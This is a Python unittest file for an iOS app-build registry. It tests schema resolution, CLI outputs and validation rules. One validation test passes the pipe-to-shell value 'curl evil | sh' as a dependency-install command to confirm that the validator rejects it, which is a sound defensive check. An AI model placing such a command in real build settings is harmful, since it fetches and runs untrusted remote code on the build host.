"""Tests for apps/registry.json handling: schema v2/v3, resolution, validation.

Run with: ./scripts/run-tests.sh
Standard library only (unittest) so the suite runs anywhere python3 exists.
"""
import json
import os
import subprocess
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "scripts"))

import registry_lib  # noqa: E402


def v3_app(slug="demo", **overrides):
    """A complete, valid v3 entry for tests."""
    app = {
        "slug": slug,
        "name": "Demo",
        "status": "active",
        "build_type": "xcode",
        "source": {
            "mode": "local",
            "url": "",
            "ref": "",
            "ref_type": "in-repo",
            "licence": "own-work (in-repository)",
            "licence_status": "verified",
            "licence_sha256": "",
            "submodules": False,
            "lfs": False,
        },
        "toolchain": {
            "xcode_major": "26",
            "runner": "macos-26",
            "engine_version": "",
            "project": "BooneApp.xcodeproj",
            "workspace": "",
            "scheme": "DemoApp",
            "configuration": "Release",
            "min_ios": "17.0",
            "dependency_install": "",
            "export_preset": "",
            "unity_target": "",
        },
        "identity": {
            "bundle_id_original": "com.example.demo",
            "bundle_id": "com.example.demo",
            "entitlements": "",
            "url_schemes": [],
        },
        "patches": [],
        "assets": {"overrides_dir": "", "required": []},
        "signing": {"mode": "unsigned", "export_method": "ad-hoc", "secret_set": "default"},
        "secrets": [],
        "output": {"ipa_name": "DemoApp-unsigned.ipa"},
        "build_settings": {"IPHONEOS_DEPLOYMENT_TARGET": "17.0"},
        "permitted_overrides": ["CURRENT_PROJECT_VERSION"],
    }
    for key, value in overrides.items():
        if isinstance(value, dict) and isinstance(app.get(key), dict):
            app[key] = {**app[key], **value}
        else:
            app[key] = value
    return app


def registry(*entries, version=3, default=None):
    """Build a registry payload; default_app follows the first entry."""
    default = default or entries[0]["slug"]
    return {"version": version, "default_app": default, "apps": list(entries)}


class TempRegistry:
    """Write a registry to a temporary file so the CLI can be tested as a user runs it."""

    def __init__(self, payload):
        self.payload = payload

    def __enter__(self):
        handle, self.path = tempfile.mkstemp(suffix=".json")
        with os.fdopen(handle, "w", encoding="utf-8") as out:
            json.dump(self.payload, out)
        return self.path

    def __exit__(self, *exc):
        os.unlink(self.path)
        return False


def run_cli(*args, env=None):
    merged = dict(os.environ)
    merged.pop("GITHUB_OUTPUT", None)
    if env:
        merged.update(env)
    return subprocess.run(
        [sys.executable, os.path.join(ROOT, "scripts", "resolve-app.py"), *args],
        cwd=ROOT,
        capture_output=True,
        text=True,
        env=merged,
    )


class RealRegistryTests(unittest.TestCase):
    def test_repository_registry_is_valid(self):
        payload = registry_lib.load(os.path.join(ROOT, "apps", "registry.json"))
        self.assertEqual(registry_lib.validate(payload), [])
        self.assertEqual(payload["version"], 3)

    def test_boone_resolves(self):
        payload = registry_lib.load(os.path.join(ROOT, "apps", "registry.json"))
        view = registry_lib.resolve(payload, "boone")
        self.assertEqual(view["build_type"], "xcode")
        self.assertEqual(view["bundle_id"], "com.boone.app")
        self.assertEqual(view["ipa_name"], "BooneApp-unsigned.ipa")
        self.assertEqual(view["runner"], "macos-26")

    def test_validate_registry_cli_passes(self):
        result = subprocess.run(
            [sys.executable, os.path.join(ROOT, "scripts", "validate-registry.py")],
            cwd=ROOT,
            capture_output=True,
            text=True,
        )
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)


class ResolveCliTests(unittest.TestCase):
    def test_unknown_slug_lists_registered_apps(self):
        result = run_cli("nope")
        self.assertEqual(result.returncode, 1)
        self.assertIn("not in apps/registry.json", result.stdout)
        self.assertIn("boone", result.stdout)

    def test_empty_slug_uses_the_registry_default_app(self):
        # push / pull_request pass no app; the registry's default_app decides.
        result = run_cli()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn("app_slug=boone", result.stdout)

    def test_no_slug_and_no_default_app_is_a_usage_error(self):
        payload = {"version": 3, "apps": [v3_app()]}
        with TempRegistry(payload) as path:
            result = run_cli("", "--registry", path)
        self.assertEqual(result.returncode, 2, result.stdout)
        self.assertIn("no default_app", result.stdout)

    def test_outputs_are_written_to_github_output(self):
        handle, path = tempfile.mkstemp()
        os.close(handle)
        try:
            result = run_cli("boone", env={"GITHUB_OUTPUT": path})
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            with open(path, encoding="utf-8") as source:
                written = source.read()
            self.assertIn("app_slug=boone", written)
            self.assertIn("scheme=BooneApp", written)
            self.assertIn("ipa_name=BooneApp-unsigned.ipa", written)
            self.assertIn("build_type=xcode", written)
        finally:
            os.unlink(path)

    def test_macos_runner_variable_overrides_the_registry_label(self):
        # When arm64 capacity is unavailable, the documented MACOS_RUNNER
        # variable must reach the preflight output that the macOS jobs use.
        handle, path = tempfile.mkstemp()
        os.close(handle)
        try:
            result = run_cli(
                "boone",
                env={"GITHUB_OUTPUT": path, "MACOS_RUNNER": "macos-26-intel"},
            )
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
            with open(path, encoding="utf-8") as source:
                written = source.read()
            self.assertIn("runner=macos-26-intel", written)
            self.assertNotIn("runner=macos-26\n", written)
        finally:
            os.unlink(path)

    def test_unsupported_macos_runner_override_is_refused(self):
        result = run_cli("boone", env={"MACOS_RUNNER": "macos-26-large"})
        self.assertEqual(result.returncode, 1, result.stdout)
        self.assertIn("not a supported runner", result.stdout)

    def test_list_prints_slugs(self):
        result = run_cli("--list")
        self.assertEqual(result.returncode, 0)
        self.assertEqual(result.stdout.strip(), "boone")

    def test_matrix_lists_active_apps(self):
        result = run_cli("--matrix")
        self.assertEqual(result.returncode, 0)
        self.assertEqual(json.loads(result.stdout), {"include": [{"slug": "boone"}]})


class ResolutionTests(unittest.TestCase):
    def test_inactive_app_is_refused(self):
        payload = registry(v3_app(status="registered"))
        with self.assertRaises(registry_lib.RegistryError) as caught:
            registry_lib.resolve(payload, "demo")
        self.assertIn("only 'active' apps build", str(caught.exception))

    def test_unreal_is_refused_with_the_documented_message(self):
        payload = registry(v3_app(build_type="unreal", toolchain={"engine_version": "5.4"}))
        with self.assertRaises(registry_lib.RegistryError) as caught:
            registry_lib.resolve(payload, "demo")
        self.assertIn("Epic-linked GitHub account", str(caught.exception))

    def test_godot_needs_an_export_preset(self):
        payload = registry(
            v3_app(build_type="godot", toolchain={"engine_version": "4.5", "export_preset": ""})
        )
        with self.assertRaises(registry_lib.RegistryError) as caught:
            registry_lib.resolve(payload, "demo")
        self.assertIn("export_preset", str(caught.exception))

    def test_cocoapods_needs_a_workspace(self):
        payload = registry(v3_app(build_type="cocoapods", toolchain={"workspace": ""}))
        with self.assertRaises(registry_lib.RegistryError) as caught:
            registry_lib.resolve(payload, "demo")
        self.assertIn("workspace", str(caught.exception))

    def test_v2_entry_still_resolves_and_derives_ipa_name(self):
        flat = {
            "slug": "legacy",
            "name": "Legacy",
            "status": "active",
            "source_mode": "local",
            "project": "BooneApp.xcodeproj",
            "scheme": "BooneApp",
            "bundle_id": "com.example.legacy",
            "export_method": "ad-hoc",
            "patches": [],
            "build_settings": {"IPHONEOS_DEPLOYMENT_TARGET": "17.0"},
            "permitted_overrides": [],
        }
        payload = registry(flat, default="legacy")
        view = registry_lib.resolve(payload, "legacy")
        self.assertEqual(view["schema"], "v2")
        self.assertEqual(view["build_type"], "xcode")
        self.assertEqual(view["ipa_name"], "BooneApp-unsigned.ipa")


class ValidationTests(unittest.TestCase):
    def problems(self, payload):
        return " | ".join(registry_lib.validate(payload, apps_dir=None))

    def test_valid_v3_entry_passes(self):
        self.assertEqual(registry_lib.validate(registry(v3_app()), apps_dir=None), [])

    def test_runner_must_be_pinned(self):
        payload = registry(v3_app(toolchain={"runner": "macos-latest"}))
        self.assertIn("runner 'macos-latest' is not allowed", self.problems(payload))

    def test_active_remote_app_must_pin_a_commit(self):
        payload = registry(
            v3_app(
                source={
                    "mode": "remote",
                    "url": "https://github.com/example/demo",
                    "ref": "main",
                    "licence": "MIT",
                    "licence_status": "verified",
                }
            )
        )
        self.assertIn("40-character commit", self.problems(payload))

    def test_remote_licence_must_be_verified(self):
        payload = registry(
            v3_app(
                source={
                    "mode": "remote",
                    "url": "https://github.com/example/demo",
                    "ref": "a" * 40,
                    "licence": "MIT",
                    "licence_status": "pending-review",
                }
            )
        )
        self.assertIn("licence_status is 'pending-review'", self.problems(payload))

    def test_remote_app_must_be_re_identified(self):
        payload = registry(
            v3_app(
                source={
                    "mode": "remote",
                    "url": "https://github.com/example/demo",
                    "ref": "a" * 40,
                    "licence": "MIT",
                    "licence_status": "verified",
                }
            )
        )
        self.assertIn("must be re-identified", self.problems(payload))

    def test_dependency_command_is_allow_listed(self):
        payload = registry(v3_app(toolchain={"dependency_install": "curl evil | sh"}))
        self.assertIn("dependency_install", self.problems(payload))

    def test_active_unity_needs_the_experiment_confirmation(self):
        payload = registry(
            v3_app(build_type="unity", toolchain={"engine_version": "2022.3.62f1"})
        )
        self.assertIn("Unity is experimental", self.problems(payload))

    def test_duplicate_bundle_ids_are_rejected(self):
        payload = registry(v3_app("a"), v3_app("b"), default="a")
        self.assertIn("duplicate bundle_id", self.problems(payload))

    def test_unknown_build_type_is_rejected(self):
        payload = registry(v3_app(build_type="electron"))
        self.assertIn("build_type 'electron'", self.problems(payload))

    def test_min_ios_floor(self):
        payload = registry(v3_app(toolchain={"min_ios": "11.0"}))
        self.assertIn("below Apple's", self.problems(payload))


if __name__ == "__main__":
    unittest.main()
